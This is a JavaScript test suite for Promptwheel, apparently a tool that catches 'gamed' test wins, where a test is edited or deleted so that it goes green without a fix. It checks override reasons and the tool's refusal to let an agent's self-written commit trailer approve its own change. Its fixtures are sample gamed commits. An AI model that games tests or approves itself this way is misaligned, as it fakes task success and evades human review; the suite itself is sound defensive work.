    assert.equal(r.verdict, 'pass', said); assert.ok(!r.mandates, `${said}: ${JSON.stringify(r.mandates)}`);
    rmSync(d, { recursive: true, force: true });
  }
  // a contract that protects itself: one hit, its own contract-frozen, saying what was loosened (a reason names one thing)
  const CF = { name: 'contract-frozen', paths: ['promptwheel.config.json'], allowable: 'flag', reason: 'the contract changes with a reason' };
  d = mk([CF, HARD], [CF]);
  let r = run(d);
  assert.equal(r.verdict, 'fail');
  assert.equal(r.mandates.length, 1, JSON.stringify(r.mandates));
  assert.equal(r.mandates[0].name, 'contract-frozen'); assert.ok(!r.mandates[0].implicit);
  assert.deepEqual(r.mandates[0].weakens, ['tests: taken out of the contract']);
  assert.deepEqual(r.allowable, ['mandate:contract-frozen']);
  assert.equal(run(d, 'retired').verdict, 'pass');
  rmSync(d, { recursive: true, force: true });
  // the CLI and the pull request comment say what was loosened, and how to let it through
  d = mk([HARD], []);
  const cli = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(cli.code, 1);
  assert.match(cli.out, /tests: taken out of the contract/);
  assert.match(cli.out, /--allow/);
  assert.match(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--markdown']).out, /tests: taken out of the contract/);
  rmSync(d, { recursive: true, force: true });
});

test('check(): a malformed config or a missing extends target throws a ConfigError (exitCode 64), never exits the host process', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'x\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'promptwheel.config.json'), '{ not json');
  assert.throws(() => check({ repo: d }), (e) => e.name === 'ConfigError' && e.exitCode === 64 && /invalid config/.test(e.message));
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ extends: './missing.json', metrics: [TODOS] }));
  assert.throws(() => check({ repo: d }), (e) => e.name === 'ConfigError' && /extends target not found/.test(e.message));
  // the CLI maps the same error to exit 64
  const cli = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record']);
  assert.equal(cli.code, 64, cli.out);
  rmSync(d, { recursive: true, force: true });
});

test('resolveBase: on the trunk itself (merge-base == HEAD) the default base is the last commit, never HEAD vs HEAD', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'x // TODO\n'); commitAll(d, 'base');
  execFileSync('git', ['branch', '-M', 'main'], { cwd: d });
  writeFileSync(join(d, 'app.js'), 'x\n'); commitAll(d, 'head');
  const r = check({ repo: d });                                     // no base/head given, on main
  assert.notEqual(r.base, r.head, 'a bare run on main must compare the last commit, not a commit to itself');
  assert.equal(r.metrics[0].status, 'improved');
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: zero-config (no config file)
function bareRepo() {
  const d = mkdtempSync(join(tmpdir(), 'pw-zc-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  return d;
}
test('zero-config: run auto-detects the test command when no config file exists', () => {
  const d = bareRepo();
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'zc', scripts: { test: 'node --test' } }));
  writeFileSync(join(d, 'a.test.mjs'), "import { test } from 'node:test'; import assert from 'node:assert'; test('t', () => assert.ok(true));\n");
  commitAll(d, 'base');
  writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'honest change');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0, r.out);   // the "auto-gating ..." note is on stderr so --json stays clean
  assert.match(r.out, /tests_pass/);
  assert.match(r.out, /PASS/);
  rmSync(d, { recursive: true, force: true });
});
test('zero-config: --no-auto restores the require-a-config behavior (exit 64)', () => {
  const d = bareRepo();
  writeFileSync(join(d, 'f.txt'), 'a'); commitAll(d, 'base'); writeFileSync(join(d, 'f.txt'), 'b'); commitAll(d, 'change');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-auto']);
  assert.equal(r.code, 64, r.out);
  assert.match(r.out, /no promptwheel\.config\.json/);
  rmSync(d, { recursive: true, force: true });
});
test('zero-config: no test command -> inert -> INCONCLUSIVE with a helpful message', () => {
  const d = bareRepo();
  writeFileSync(join(d, 'f.txt'), 'a'); commitAll(d, 'base'); writeFileSync(join(d, 'f.txt'), 'b'); commitAll(d, 'change');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 3, r.out);   // inconclusive, never a fake green
  assert.match(r.out, /never ran|INCONCLUSIVE/);
  rmSync(d, { recursive: true, force: true });
});
test('check(): falls back to auto-config when no config file exists', () => {
  const d = bareRepo();
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'zc', scripts: { test: 'node --test' } }));
  writeFileSync(join(d, 'a.test.mjs'), "import { test } from 'node:test'; import assert from 'node:assert'; test('t', () => assert.ok(true));\n");
  commitAll(d, 'base'); writeFileSync(join(d, 'note.txt'), 'x'); commitAll(d, 'change');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.metrics[0].name, 'tests_pass');
  assert.equal(r.verdict, 'pass', JSON.stringify(r.metrics));
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: Promptwheel-Allow (declared override; Sawbuck-Allow is an alias)
const CALC = (expect) => `import { test } from 'node:test'; import assert from 'node:assert'; import { sub } from './calc.mjs'; test('s', () => assert.strictEqual(sub(5, 3), ${expect}));\n`;
function gamedRepo() {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a + b;\n');   // BUG
  writeFileSync(join(d, 'calc.test.mjs'), CALC(2)); commitAll(d, 'base: red');
  writeFileSync(join(d, 'calc.test.mjs'), CALC(8));                               // the test-only "win"
  return d;
}
test('Promptwheel-Allow: a gamed win declared intentional reads PASS, recorded in report.allowed', () => {
  const d = gamedRepo();
  commitAll(d, 'correct the test\n\nPromptwheel-Allow: the old test asserted the wrong value');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'pass', JSON.stringify(r));
  assert.ok(r.allowed && r.allowed.reason.includes('wrong value') && r.allowed.cleared.includes('tests_pass'), JSON.stringify(r.allowed));
  assert.equal(r.metrics[0].allowed, true);
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('Promptwheel-Allow: the --allow / allow option overrides for a committed or working run', () => {
  const d = gamedRepo();
  commitAll(d, 'edit the test, no declaration');
  assert.equal(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).verdict, 'gamed');   // undeclared = gamed
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD', allow: 'the spec changed to 8' });
  assert.equal(r.verdict, 'pass', JSON.stringify(r));
  assert.equal(r.allowed.reason, 'the spec changed to 8');
  rmSync(d, { recursive: true, force: true });
});
// One reason, more than one thing. From an outside report: a reason written about a config change also waved through a
// gamed test in the same change. Now a reason lets through only what it names when there is more than one thing.
function twoThings(over = {}) {
  const d = mkdtempSync(join(tmpdir(), 'pw-two-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, ...over,
    metrics: [{ name: 'tests_pass', cmd: 'node --test calc.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }],
    mandates: [{ name: 'notes-frozen', paths: ['NOTES.md'], allowable: 'flag', reason: 'a person changes the notes' }] }));
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a + b;\n');   // BUG
  writeFileSync(join(d, 'calc.test.mjs'), CALC(2)); writeFileSync(join(d, 'NOTES.md'), 'as it was\n'); commitAll(d, 'base: red');
  writeFileSync(join(d, 'calc.test.mjs'), CALC(8)); writeFileSync(join(d, 'NOTES.md'), 'changed\n');   // a gamed test and a protected path, one change
  return d;
}
test('--allow: one reason does not let two things through unless it names each; naming one lets that one through', () => {
  const d = twoThings(); commitAll(d, 'edit the test and the notes');
  const run = (reason) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', ...(reason ? ['--allow', reason] : [])]); return { code: r.code, rep: reportOf(r.out) }; };
  const both = ['tests_pass', 'mandate:notes-frozen'];
  let r = run();
  assert.notEqual(r.code, 0); assert.deepEqual(r.rep.allowable, both, 'the report names what a reason could let through');
  assert.equal(r.rep.allowed, undefined);
  // the report's own case: a reason about the notes, and the gamed test rides along
  r = run('the notes were out of date');
  assert.notEqual(r.code, 0, 'a reason that names neither lets neither through');
  assert.deepEqual(r.rep.allowed, { reason: 'the notes were out of date', cleared: [] }); assert.deepEqual(r.rep.allowable, both);
  assert.equal(r.rep.metrics[0].gamed, true); assert.ok(r.rep.mandates.some((m) => m.name === 'notes-frozen'));
  assert.equal(conformsToContract(r.rep).ok, true, conformsToContract(r.rep).errors.join('; '));
  const text = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--allow', 'the notes were out of date']).out;
  assert.match(text, /--allow "tests_pass, notes-frozen: <reason>"/, 'the line to copy names each one');
  assert.doesNotMatch(text, /✓ allowed/);
  // naming one lets that one through, and the other still stands
  r = run('notes-frozen: the notes were out of date');
  assert.equal(r.rep.verdict, 'gamed'); assert.deepEqual(r.rep.allowed.cleared, ['mandate:notes-frozen']); assert.equal(r.rep.mandates, undefined);
  r = run('tests_pass: the spec changed to 8');
  assert.equal(r.rep.verdict, 'fail'); assert.deepEqual(r.rep.allowed.cleared, ['tests_pass']); assert.equal(r.rep.metrics[0].allowed, true);
  assert.ok(r.rep.mandates.some((m) => m.name === 'notes-frozen'));
  // a name is a whole word: tests_passing is not tests_pass
  r = run('tests_passing again, notes-frozen-ish');
  assert.deepEqual(r.rep.allowed.cleared, []);
  // naming each lets each through, in any case, with or without the mandate: prefix
  for (const reason of ['tests_pass, notes-frozen: the spec changed and the notes follow', 'TESTS_PASS and mandate:notes-frozen, reviewed']) {
    r = run(reason);
    assert.equal(r.code, 0, reason); assert.equal(r.rep.verdict, 'pass'); assert.deepEqual(r.rep.allowed.cleared, both);
    assert.equal(conformsToContract(r.rep).ok, true, conformsToContract(r.rep).errors.join('; '));
  }
  rmSync(d, { recursive: true, force: true });
});
test('--allow: what a reason cannot clear does not count toward more than one thing (a trailer and a flag-only rule)', () => {
  const d = twoThings(); commitAll(d, 'edit the test and the notes\n\nPromptwheel-Allow: the spec changed to 8');
  const r = reportOf(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']).out);
  assert.deepEqual(r.allowed, { reason: 'the spec changed to 8', cleared: ['tests_pass'] }, 'the trailer can clear only the test, so it is one thing and needs no name');
  assert.equal(r.verdict, 'fail', 'the flag-only rule still stands'); assert.deepEqual(r.allowable, ['tests_pass', 'mandate:notes-frozen']);
  // a trailer that names the flag-only rule still cannot clear it: an agent can write a trailer
  execFileSync('git', ['commit', '-q', '--amend', '-m', 'edit the test and the notes\n\nPromptwheel-Allow: tests_pass, notes-frozen: approving myself'], { cwd: d });
  const r2 = reportOf(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json']).out);
  assert.deepEqual(r2.allowed.cleared, ['tests_pass']); assert.equal(r2.verdict, 'fail'); assert.ok(r2.mandates.some((m) => m.name === 'notes-frozen'));
  rmSync(d, { recursive: true, force: true });
});
// A test removed on purpose. The default contract guards the count of tests, of skips and of assertions, and until
// 0.8.13 no reason reached those three: a person who dropped an unwanted test failed the check whatever they declared
// (found by typing it on 2026-11-16, proof-bench/yes-counts). They take a reason by the flag now, never by a trailer.
function defaultContract({ red = false, mandate = false } = {}) {
  const d = mkdtempSync(join(tmpdir(), 'pw-yes-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), '{"name":"x","scripts":{"test":"node --test"}}');
  writeFileSync(join(d, 'src.mjs'), `export const add=(a,b)=>a${red ? '-' : '+'}b;\nexport const mul=(a,b)=>a*b;\n`);
  writeFileSync(join(d, 'x.test.mjs'), YES_TESTS(true));
  assert.equal(pw(d, ['init']).code, 0);
  if (mandate) {
    const f = join(d, 'promptwheel.config.json'); const c = JSON.parse(readFileSync(f, 'utf8'));
    c.mandates = [...(c.mandates || []), { name: 'notes-frozen', paths: ['NOTES.md'], allowable: 'flag', reason: 'a person changes the notes' }];
    writeFileSync(f, JSON.stringify(c, null, 2) + '\n'); writeFileSync(join(d, 'NOTES.md'), 'as it was\n');
  }
  commitAll(d, 'base');
  return d;
}
// test "add" is the one a change removes; "mul" stays
const YES_TESTS = (withAdd) => "import {test} from 'node:test'; import assert from 'node:assert'; import {add, mul} from './src.mjs';\n" + (withAdd ? "test('add', () => assert.equal(add(2,2),4));\n" : '') + "test('mul', () => assert.equal(mul(2,3),6));\n";
const TEST_KIND = ['tests_pass', 'test_count', 'skipped_tests', 'assertions'];
const yesRun = (d, reason) => { const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--json', ...(reason ? ['--allow', reason] : [])]); return { code: r.code, rep: reportOf(r.out) }; };
test('the default contract: the three test counts take a reason by the flag, and the silencer count does not', () => {
  const d = defaultContract();
  const m = Object.fromEntries(JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8')).metrics.map((x) => [x.name, x]));
  for (const n of ['test_count', 'skipped_tests', 'assertions']) assert.equal(m[n].allowable, 'flag', n);
  assert.equal(m.suppressions.allowable, undefined, 'a new silencer is not a removed test'); assert.equal(m.tests_pass.allowable, undefined);
  rmSync(d, { recursive: true, force: true });
});
test('a passing test a person removes on purpose: the check fails, their reason by the flag passes it, and a trailer does not', () => {
  const d = defaultContract();
  writeFileSync(join(d, 'x.test.mjs'), YES_TESTS(false)); commitAll(d, 'drop the add test');
  let r = yesRun(d);
  assert.equal(r.code, 1); assert.equal(r.rep.verdict, 'fail');
  assert.ok((r.rep.allowable || []).includes('test_count'), `the report says a reason can reach the count: ${JSON.stringify(r.rep.allowable)}`);
  assert.ok(r.rep.allowable.every((l) => TEST_KIND.includes(l)), JSON.stringify(r.rep.allowable));
  const text = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto']).out;
  assert.match(text, /--allow "<reason>"/, 'one kind of thing: the line to copy needs no names'); assert.doesNotMatch(text, /more than one thing/);
  r = yesRun(d, 'that test is obsolete');
  assert.equal(r.code, 0, JSON.stringify(r.rep.allowed)); assert.equal(r.rep.verdict, 'pass');
  assert.ok(r.rep.allowed.cleared.includes('test_count')); assert.equal(r.rep.allowed.reason, 'that test is obsolete');
  assert.equal(r.rep.metrics.find((x) => x.name === 'test_count').allowed, true);
  assert.equal(conformsToContract(r.rep).ok, true, conformsToContract(r.rep).errors.join('; '));
  // an agent can write a trailer, so a trailer does not reach a count
  execFileSync('git', ['commit', '-q', '--amend', '-m', 'drop the add test\n\nPromptwheel-Allow: test_count: that test is obsolete'], { cwd: d });
  r = yesRun(d);
  assert.equal(r.code, 1); assert.ok(!r.rep.allowed || !r.rep.allowed.cleared.includes('test_count'));
  rmSync(d, { recursive: true, force: true });
});
test('a failing test a person removes on purpose: one reason takes the gamed green and its counts together, since they are one act', () => {
  const d = defaultContract({ red: true });
  writeFileSync(join(d, 'x.test.mjs'), YES_TESTS(false)); commitAll(d, 'drop the failing add test');
  let r = yesRun(d);
  assert.notEqual(r.code, 0); assert.equal(r.rep.metrics.find((x) => x.name === 'tests_pass').gamed, true);
  assert.ok(r.rep.allowable.includes('tests_pass') && r.rep.allowable.includes('test_count'), JSON.stringify(r.rep.allowable));
  r = yesRun(d, 'we dropped that feature');
  assert.equal(r.code, 0, JSON.stringify(r.rep.allowed)); assert.equal(r.rep.verdict, 'pass');
  assert.ok(r.rep.allowed.cleared.includes('tests_pass') && r.rep.allowed.cleared.includes('test_count'));
  rmSync(d, { recursive: true, force: true });
});
test('the tests are one thing and a protected path is another: a plain reason takes neither, and naming one test check takes them all', () => {
  const d = defaultContract({ red: true, mandate: true });
  writeFileSync(join(d, 'x.test.mjs'), YES_TESTS(false)); writeFileSync(join(d, 'NOTES.md'), 'changed\n'); commitAll(d, 'drop the failing test and edit the notes');
  let r = yesRun(d, 'we dropped that feature');
  assert.notEqual(r.code, 0); assert.deepEqual(r.rep.allowed.cleared, [], 'two kinds of thing: a reason that names neither takes neither');
  const text = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--no-auto', '--allow', 'we dropped that feature']).out;
  assert.match(text, /--allow "[^"]*tests_pass[^"]*notes-frozen: <reason>"/, 'the line to copy names them');
  r = yesRun(d, 'tests_pass: we dropped that feature');
  assert.equal(r.rep.verdict, 'fail', 'the protected path still stands');
  assert.ok(r.rep.allowed.cleared.includes('tests_pass') && r.rep.allowed.cleared.includes('test_count'), `naming one test check takes the tests: ${JSON.stringify(r.rep.allowed.cleared)}`);
  assert.ok(!r.rep.allowed.cleared.includes('mandate:notes-frozen')); assert.ok(r.rep.mandates.some((m) => m.name === 'notes-frozen'));
  r = yesRun(d, 'tests_pass and notes-frozen: we dropped that feature and the notes follow');
  assert.equal(r.code, 0, JSON.stringify(r.rep.allowed)); assert.equal(r.rep.verdict, 'pass');
  rmSync(d, { recursive: true, force: true });
});
test('a new lint silencer beside a gamed test is not one of the tests: a plain reason takes the test alone, and the silencer still fails the check', () => {
  const d = defaultContract({ red: true });
  writeFileSync(join(d, 'x.test.mjs'), YES_TESTS(true).replace('add(2,2),4', 'add(2,2),0'));
  writeFileSync(join(d, 'src.mjs'), 'export const add=(a,b)=>a-b; // eslint-disable-line no-unused-vars\nexport const mul=(a,b)=>a*b;\n');
  commitAll(d, 'edit the assertion and silence a rule');
  const r = yesRun(d, 'the test was wrong');
  assert.deepEqual(r.rep.allowed.cleared, ['tests_pass']); assert.equal(r.rep.verdict, 'fail');
  assert.equal(r.rep.metrics.find((x) => x.name === 'suppressions').ok, false);
  rmSync(d, { recursive: true, force: true });
});
test('Sawbuck-Allow (alias): covers an intentional test DELETE (not just an edit)', () => {
  const d = tmpRepo([{ name: 'tests_pass', cmd: 'node --test *.test.mjs 2>&1', extract: 'exit', direction: 'pass', guard: true }]);
  writeFileSync(join(d, 'calc.mjs'), 'export const sub = (a, b) => a + b;\n');
  writeFileSync(join(d, 'calc.test.mjs'), CALC(2)); commitAll(d, 'base: red');
  execFileSync('git', ['rm', '-q', 'calc.test.mjs'], { cwd: d });
  writeFileSync(join(d, 'keep.test.mjs'), "import { test } from 'node:test'; test('noop', () => {});\n");
  commitAll(d, 'drop the obsolete test\n\nSawbuck-Allow: the feature was removed, its test is obsolete');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'pass', JSON.stringify(r));   // without the trailer this is GAMED (proven elsewhere)
  assert.ok(r.allowed, 'the delete was acknowledged');
  rmSync(d, { recursive: true, force: true });
});
test('allowTrailer: false and PROMPTWHEEL_NO_ALLOW_TRAILER stop a trailer clearing a gamed win; the flag still does', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-notrailer-'));
  const g = (a) => execFileSync('git', a, { cwd: d, stdio: 'ignore' });
  g(['init', '-q']); g(['config', 'user.email', 'a@b.c']); g(['config', 'user.name', 'a']);
  const cfg = { repeat: 1, metrics: [{ name: 'ok', cmd: 'node check.test.mjs', extract: 'exit', direction: 'pass', guard: true }] };
  writeFileSync(join(d, 'check.test.mjs'), 'process.exit(1);\n');
  writeFileSync(join(d, 'src.js'), 'export const a = 1;\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(cfg));
  commitAll(d, 'base');
  writeFileSync(join(d, 'check.test.mjs'), 'process.exit(0);\n');
  commitAll(d, 'the test now passes\n\nPromptwheel-Allow: an agent approving itself');
  const run = (extra = [], env = {}) => { try { return { code: 0, out: execFileSync('node', [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record', '--json', ...extra], { cwd: d, encoding: 'utf8', env: { ...process.env, ...env }, stdio: ['ignore', 'pipe', 'ignore'] }) }; } catch (e) { return { code: e.status, out: String(e.stdout) }; } };
  assert.equal(run().code, 0, 'the default keeps the documented trailer');
  assert.equal(run([], { PROMPTWHEEL_NO_ALLOW_TRAILER: '1' }).code, 2, 'off by the caller: gamed');
  assert.equal(run(['--allow', 'a person read it'], { PROMPTWHEEL_NO_ALLOW_TRAILER: '1' }).code, 0, 'the flag still counts');
  // off by the contract at the base ref; a change that re-enables it in the same diff does not get the trailer
  g(['reset', '-q', '--hard', 'HEAD~1']);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...cfg, allowTrailer: false })); commitAll(d, 'contract: trailers off');
  writeFileSync(join(d, 'check.test.mjs'), 'process.exit(0);\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(cfg));
  commitAll(d, 'pass, and trailers back on\n\nPromptwheel-Allow: an agent approving itself');
  assert.notEqual(run().code, 0, 'the committed contract holds');
});

test('Promptwheel-Allow: a trailer with no reason does NOT override (still gamed); the retired Allow-Gamed name is not honored', () => {
  const d = gamedRepo();
  commitAll(d, 'edit\n\nPromptwheel-Allow:   ');   // empty reason
  assert.equal(check({ repo: d, base: 'HEAD~1', head: 'HEAD' }).verdict, 'gamed');
  rmSync(d, { recursive: true, force: true });
  const d2 = gamedRepo();
  commitAll(d2, 'edit\n\nAllow-Gamed: a reason under the dropped trailer name');
  assert.equal(check({ repo: d2, base: 'HEAD~1', head: 'HEAD' }).verdict, 'gamed');
  rmSync(d2, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: usage/config errors exit 64, never a verdict code
test('a broken config exits 64 (EX_USAGE), so a typo can never read as GAMED (2) in CI', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'promptwheel.config.json'), '{ "metrics": [ this is not json');   // malformed
  let r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 64, r.out); assert.match(r.out, /invalid config/);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics: [] }));   // no metrics
  r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 64, r.out); assert.match(r.out, /non-empty array/);
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, extends: './missing.json', metrics: [TODOS] }));
  r = pw(d, ['run', '--base', 'HEAD', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 64, r.out); assert.match(r.out, /extends target not found/);
  r = pw(d, ['init', '--preset', 'nope']);                  // unknown preset
  assert.equal(r.code, 64, r.out);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: CLI entry (version / help / unknown)
test('cli: --version prints the package version (exit 0); --help exits 0; an unknown command exits 64', () => {
  const pkgVersion = JSON.parse(readFileSync(join(dirname(ENGINE), '..', 'package.json'), 'utf8')).version;
  const d = tmpRepo([TODOS]);
  let r = pw(d, ['--version']);
  assert.equal(r.code, 0); assert.equal(r.out.trim(), pkgVersion);
  r = pw(d, ['-v']);
  assert.equal(r.code, 0); assert.equal(r.out.trim(), pkgVersion);
  r = pw(d, ['--help']);
  assert.equal(r.code, 0); assert.match(r.out, /promptwheel run/);
  r = pw(d, []);
  assert.equal(r.code, 0); assert.match(r.out, /promptwheel run/);
  r = pw(d, ['frobnicate']);
  assert.equal(r.code, 64); assert.match(r.out, /unknown command: frobnicate/);
  rmSync(d, { recursive: true, force: true });
});

// ---------------------------------------------------- integration: build-setup detection (inert gap)
test('init: detects a build step so a build-dependent gate measures instead of reading inert', () => {
  const d = mkdtempSync(join(tmpdir(), 'pw-build-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), 'dist/\n.promptwheel/\n');
  writeFileSync(join(d, 'package.json'), JSON.stringify({ name: 'b', scripts: { build: 'mkdir -p dist && cp src.mjs dist/index.mjs', test: 'node --test app.test.mjs 2>&1' } }));
  writeFileSync(join(d, 'src.mjs'), 'export const v = 1;\n');
  writeFileSync(join(d, 'app.test.mjs'), "import { test } from 'node:test'; import assert from 'node:assert'; import { v } from './dist/index.mjs'; test('v', () => assert.strictEqual(v, 2));\n");
  commitAll(d, 'base: red, test wants v===2');
  writeFileSync(join(d, 'src.mjs'), 'export const v = 2;\n'); commitAll(d, 'fix: v=2');
  assert.equal(pw(d, ['init', '--force']).code, 0);
  const cfg = JSON.parse(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'));
  assert.match(cfg.setup || '', /npm run build/, 'init detected the build step');
  // WITH the build the gate measures the real 0->1 (PASS); the test imports dist/ the build makes
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /PASS/);
  // and with the setup stripped it is honestly inert (INCONCLUSIVE, exit 3), never a fake green
  delete cfg.setup; writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify(cfg));
  assert.equal(pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']).code, 3);
  rmSync(d, { recursive: true, force: true });
});

// ------------------------------------------- review 4: a win the engine cannot re-prove is never a pass
test('gaming: a test-only win plus a NEW BINARY file under src/ reads GAMED (the --binary patch applies; it used to read PASS)', () => {
  const d = gamedRepo();                       // calc.mjs has the bug, the test was edited to expect it
  mkdirSync(join(d, 'src'), { recursive: true });
  writeFileSync(join(d, 'src', 'blob.bin'), Buffer.from([0, 1, 2, 255, 0, 7, 9, 0]));   // a NUL byte: git treats it as binary
  commitAll(d, 'edit the test and add a blob');
  const r = check({ repo: d, base: 'HEAD~1', head: 'HEAD' });
  assert.equal(r.verdict, 'gamed', JSON.stringify(r.metrics));
  assert.equal(r.metrics[0].gamed, true);
  assert.equal(r.metrics[0].unprovable, undefined, 'the binary source patch applied, so the win was judged, not skipped');
  assert.equal(conformsToContract(r).ok, true, conformsToContract(r).errors.join('; '));
  rmSync(d, { recursive: true, force: true });
});
test('deriveVerdict: an improved metric whose source-only re-run could not be applied is INCONCLUSIVE, never pass', () => {
  const j = judgeGaming({ direction: 'pass', before: 0, after: 1 }, { samples: [], hadSourceChange: true, applyFailed: true });
  assert.equal(j.gamed, null); assert.equal(j.unprovable, true);
  const improved = { name: 'tests_pass', guard: true, ok: true, status: 'improved' };
  assert.equal(deriveVerdict([{ ...improved, gamed: null, unprovable: true }]), 'inconclusive');
  assert.equal(verdictExitCode(deriveVerdict([{ ...improved, gamed: null, unprovable: true }])), 3);
  assert.equal(deriveVerdict([{ ...improved, gamed: false, retained: 1 }]), 'pass');
  assert.equal(deriveVerdict([{ ...improved, gamed: true }]), 'gamed');
  assert.equal(deriveVerdict([{ ...improved, gamed: null, unprovable: true }, { name: 'x', guard: true, ok: false, status: 'regressed' }]), 'fail');   // fail still outranks
  assert.equal(deriveVerdict([{ ...improved, gamed: null, unprovable: true }], null, true), 'fail');                                                  // so does a mandate
  assert.equal(deriveVerdict([{ name: 'g', guard: true, ok: true, status: 'unchanged', inert: true }]), 'inconclusive');                               // the inert rule still holds
  assert.equal(deriveVerdict([{ name: 'g', guard: true, ok: true, status: 'unchanged', inert: true }, { ...improved, gamed: false }]), 'pass');       // and still never buries a real win
  // the contract check refuses a pass that carries an unprovable win
  const rep = { base: 'a', head: 'b', repeat: 1, mode: 'refs', verdict: 'pass', metrics: [{ name: 'tests_pass', direction: 'pass', guard: true, before: 0, after: 1, delta: 1, status: 'improved', ok: true, confidence: 'high', noise: 0, gamed: null, unprovable: true }] };
  assert.equal(conformsToContract(rep).ok, false);
  assert.match(conformsToContract(rep).errors.join('; '), /unprovable/);
  assert.equal(conformsToContract({ ...rep, verdict: 'inconclusive' }).ok, true, conformsToContract({ ...rep, verdict: 'inconclusive' }).errors.join('; '));
});

// --------------------------------------------- review 4: git preconditions are usage errors (64), never a verdict
test('exit 64: a non-repo cwd, a base ref missing from this clone (shallow-checkout hint), a single commit with no --base', () => {
  const nonRepo = mkdtempSync(join(tmpdir(), 'pw-norepo-'));
  let r = pw(nonRepo, ['run', '--no-record']);
  assert.equal(r.code, 64, r.out); assert.match(r.out, /not inside a git repository/);
  assert.doesNotMatch(r.out, /at .*promptwheel\.mjs:\d+/, 'no stack trace');
  assert.doesNotMatch(r.out, /fatal:/, 'git\'s own stderr is not leaked above the usage line');
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'only');
  r = pw(d, ['run', '--base', '0000000000000000000000000000000000000000', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 64, r.out); assert.match(r.out, /base ref "0{40}" is not in this clone/); assert.match(r.out, /fetch-depth: 0/);
  r = pw(d, ['run', '--no-record']);              // one commit, no trunk to merge-base against, no HEAD~1
  assert.equal(r.code, 64, r.out); assert.match(r.out, /no commit to compare against/); assert.match(r.out, /--working/);
  // the library throws the same ConfigError
